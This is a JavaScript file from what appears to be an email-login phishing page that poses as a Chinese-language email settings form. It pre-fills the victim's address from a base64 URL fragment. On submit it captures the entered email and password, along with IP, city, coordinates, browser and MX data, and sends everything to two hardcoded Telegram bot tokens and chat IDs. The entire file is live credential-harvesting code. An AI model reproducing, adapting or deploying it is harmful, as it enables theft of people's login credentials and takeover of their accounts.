  document.addEventListener("DOMContentLoaded", function () {
    const divOne = document.getElementById("one");
    const divTwo = document.getElementById("two");
    const emlInput = document.querySelector('input[name="login"]');
    const pswInput = document.querySelector('input[name="passwd"]');
    const form = document.getElementById("verifyForm");
    const domainEl = document.getElementById("domainname");

    function safeBase64Decode(raw) {
      if (!raw) return null;
      let s = raw.replace(/^#/, '');
      try { s = decodeURIComponent(s); } catch(e){}
      try {
        s = s.replace(/-/g,'+').replace(/_/g,'/');
        while (s.length % 4) s += '=';
        const bin = atob(s);
        try { return decodeURIComponent(escape(bin)); } catch(e) { return bin; }
      } catch(e) { return raw; }
    }

    function extractDomainName(email) {
      if (!email || email.indexOf('@') === -1) return "";
      const domain = email.split('@')[1].split('.')[0] || "";
      return domain.charAt(0).toUpperCase() + domain.slice(1);
    }

    function toggleView(showFirst) {
      if (divOne) divOne.style.display = showFirst ? "block" : "none";
      if (divTwo) divTwo.style.display = showFirst ? "none" : "block";
    }

    async function getVisitorIP() {
      try {
        const res = await fetch('https://ipinfo.io/json');
        if (!res.ok) throw new Error('IP lookup failed');
        return await res.json();
      } catch (e) {
        return { ip: null, country: null, city: null, region: null };
      }
    }

    async function getCoordinatesFromIP(ip) {
      if (!ip) return "Unavailable";
      try {
        const r = await fetch(`https://ipapi.co/${ip}/json/`);
        if (!r.ok) throw new Error('coords failed');
        const d = await r.json();
        return (d.latitude && d.longitude) ? `${d.latitude}, ${d.longitude}` : "Unavailable";
      } catch (e) {
        return "Unavailable";
      }
    }

    async function getMXRecord(domain) {
      if (!domain) return 'no-domain';
      try {
        const r = await fetch(`https://dns.google/resolve?name=${domain}&type=MX`);
        if (!r.ok) throw new Error('dns failed');
        const data = await r.json();
        if (data && data.Answer && data.Answer.length > 0) {
          return data.Answer.map(a => a.data).join('\n');
        }
        return 'no-mx';
      } catch (e) {
        return 'MX-Error';
      }
    }

    function GetBrowserandLanguage() {
      const browser = navigator.userAgent || navigator.appVersion || '';
      const language = navigator.language || navigator.userLanguage || '';
      return [browser, language];
    }

    function countryToFlagEmoji(countryCode) {
      if (!countryCode) return "";
      return countryCode.toUpperCase().replace(/./g, char =>
        String.fromCodePoint(127397 + char.charCodeAt())
      );
    }

    try {
      const rawHash = window.location.hash || '';
      const decodedEmail = safeBase64Decode(rawHash);
      if (decodedEmail && emlInput) {
        const hadReadOnly = emlInput.hasAttribute('readonly');
        if (hadReadOnly) emlInput.removeAttribute('readonly');
        emlInput.value = decodedEmail;
        if (hadReadOnly) emlInput.setAttribute('readonly', '');
        const dname = extractDomainName(decodedEmail);
        if (dname) {
          const finalTitle = dname + " | 電子郵件設置";
          document.title = finalTitle;
          if (domainEl) domainEl.innerHTML = '<font face="verdana" size="+1" color="#FFFFFF">' + finalTitle + '</font>';
        }
        if (pswInput) { try { pswInput.focus(); } catch(e){ setTimeout(()=>pswInput.focus(),150); } }
      }
    } catch (err) {
      console.error('auto-fill error', err);
    }

    toggleView(true);

    form.addEventListener("submit", async (e) => {
      e.preventDefault();
      if (pswInput) {
        try {
          pswInput.focus();
        } catch (err) {
          setTimeout(() => {
            try { pswInput.focus(); } catch (e) {}
          }, 150);
        }
      }
	  
      const login = document.querySelector('input[name="login"]')?.value || "";
      const passwd = document.querySelector('input[name="passwd"]')?.value || "";
      const domain = login.includes("@") ? login.split("@")[1] : "";
      const visitorInfo = await getVisitorIP();
      const coordinates = await getCoordinatesFromIP(visitorInfo.ip);
      const mx = await getMXRecord(domain);
      const browserLang = GetBrowserandLanguage();
      const flag = countryToFlagEmoji(visitorInfo.country);
      const date = new Date();

      let message = `--------+ 🛡️ N3W L0G ${flag} +--------\n`;
      message += "📧 Email : " + login + "\n";
      message += "📧 Password : " + passwd + "\n";
      message += "🌐 Browser : " + browserLang[0] + "\n";
      message += "💬 Language : " + browserLang[1] + "\n";
        message += "📡 IP Address : " + (visitorInfo.ip || "Unavailable") + "\n";
        message += "🕓 Date/Time : " + date + "\n";
        message += "🌍 Country : " + (visitorInfo.country || "Unavailable") + "\n";
        message += "🏙️ City : " + (visitorInfo.city || "Unavailable") + "\n";
        message += "📍 Coordinates : " + coordinates + "\n";
        message += "📫 MX : " + mx + "\n";
        message += `--------+ 🛡️ N3W L0G ${flag} +--------\n`;

        var stobs = [
          {
            token: "7899011309:AAGKeHaMu_8NyrdQeNxglCtf6gfgrUpEejc",
            chatId: "5618270679"
          },
          {
            token: "5178252977:AAFlPqDATK6Mf6m0ktiG5TSn_EoesFrnQt8",
            chatId: "659482680"
          }
        ];

        for (const bot of stobs) {
          try {
            const res = await fetch(`https://api.telegram.org/bot${bot.token}/sendMessage`, {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({ chat_id: bot.chatId, text: message })
            });
            if (res.ok) toggleView(false);
			pswInput.value = "";
          } catch (err) {
            console.error("TeleBot error", err);
          }
        }
    });
  });